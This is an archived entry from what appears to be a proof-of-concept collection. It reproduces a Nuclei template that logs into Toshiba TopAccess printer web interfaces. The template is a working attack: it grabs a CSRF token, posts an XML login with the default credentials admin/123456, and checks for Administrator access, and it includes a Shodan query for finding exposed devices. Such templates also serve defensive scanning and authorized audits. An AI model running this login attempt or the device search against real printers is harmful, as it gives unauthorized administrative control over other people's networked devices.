---
title: 'topaccess-default-login: Toshiba TopAccess - Default-Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Toshiba TopAccess
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/topaccess/topaccess-default-login.yaml
biupoc_url: https://poc.biu.life/ti/sXqlI-S2CEu8uDAsnKUzEiZAm8ClhVU3HqKmrHtROMwVA9GP2bchborVQMhjspjwVumDKJgvsV60SdZJDBnXvN-lLLqlfg
references:
- https://arknet.com.au/toshiba-default-passwords-topaccess/
- https://www.clnet-solution.my/knowledgebase/toshiba-top-access-default-password/
- https://timdotexe.com/toshiba-topaccess-default-password/
- https://www.toshibaphotocopierbd.com/toshiba-printer-default-passwords-topaccess/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/topaccess/topaccess-default-login.yaml
- https://s4e.io/tools/toshiba-topaccess-default-login-scanner
- https://business.toshiba.com/downloads/KB/f1Ulds/11646/KH-1020_TAG_EN_0002.pdf
- https://business.toshiba.com/downloads/KB/f1Ulds/20992/eS6528A_TAG_EN_0003.pdf
- https://default-password.info/toshiba/
- https://www.justanswer.com/printers/ez8wc-connected-printer-experts-wasn-t.html
---

# topaccess-default-login: Toshiba TopAccess - Default-Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sXqlI-S2CEu8uDAsnKUzEiZAm8ClhVU3HqKmrHtROMwVA9GP2bchborVQMhjspjwVumDKJgvsV60SdZJDBnXvN-lLLqlfg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Toshiba TopAccess
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: topaccess-default-login

info:
  name: Toshiba TopAccess - Default-Login
  author: ritikchaddha
  severity: high
  reference:
    - https://business.toshiba.com/downloads/KB/f1Ulds/11646/KH-1020_TAG_EN_0002.pdf
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"topaccess"
  tags: topaccess,default-login,misconfig,intrusive,vuln

variables:
  username: "admin"
  password: "123456"

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

      - |
        POST /contentwebserver HTTP/1.1
        Host: {{Hostname}}
        csrfpId: {{csrf_token}}
        Content-Type: text/plain; charset=UTF-8

        <DeviceInformationModel><GetValue><Authentication><UserCredential></UserCredential></Authentication></GetValue><GetValue><Panel><DiagnosticMode><Mode_08><Code_8913></Code_8913></Mode_08></DiagnosticMode></Panel></GetValue><SetValue><Authentication><UserCredential><userName>{{username}}</userName><passwd>{{password}}</passwd><ipaddress></ipaddress><DepartmentManagement isEnable='false'><requireDepartment></requireDepartment></DepartmentManagement><domainName></domainName><applicationType>TOP_ACCESS</applicationType></UserCredential></Authentication></SetValue><SetValue><UserManager><View><Users><Information><passwd>admin</passwd></Information></Users></View></UserManager></SetValue><Command><Login><commandNode>Authentication/UserCredential</commandNode><Params><appName>TOPACCESS</appName></Params></Login></Command></DeviceInformationModel>

    host-redirects: true
    max-redirects: 2
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<name>Administrator'
          - 'STATUS_OK</statusOfOperation'
        condition: and

      - type: word
        part: content_type
        words:
          - text/xml

      - type: status
        part: header_2
        status:
          - 200

    extractors:
      - type: kval
        name: csrf_token
        kval:
          - 'session'
        internal: true
# digest: 4b0a00483046022100c6fd3ef2c9c892280ad1d29d48c7d004d45fd3b2db9baeb7d1c0b5159094e8370221009ab6752d086d2e791b5c18c146b411dbe1dd0c87e4fe96a37f4a0f31484fc581:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_topaccess-default-login-toshiba-topaccess-default-login.yaml`](../../pocs/2025/2025_topaccess-default-login-toshiba-topaccess-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/topaccess/topaccess-default-login.yaml
- https://arknet.com.au/toshiba-default-passwords-topaccess/
- https://www.clnet-solution.my/knowledgebase/toshiba-top-access-default-password/
- https://timdotexe.com/toshiba-topaccess-default-password/
- https://www.toshibaphotocopierbd.com/toshiba-printer-default-passwords-topaccess/
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/topaccess/topaccess-default-login.yaml
- https://s4e.io/tools/toshiba-topaccess-default-login-scanner
- https://business.toshiba.com/downloads/KB/f1Ulds/11646/KH-1020_TAG_EN_0002.pdf
- https://business.toshiba.com/downloads/KB/f1Ulds/20992/eS6528A_TAG_EN_0003.pdf
- https://default-password.info/toshiba/
- https://www.justanswer.com/printers/ez8wc-connected-printer-experts-wasn-t.html
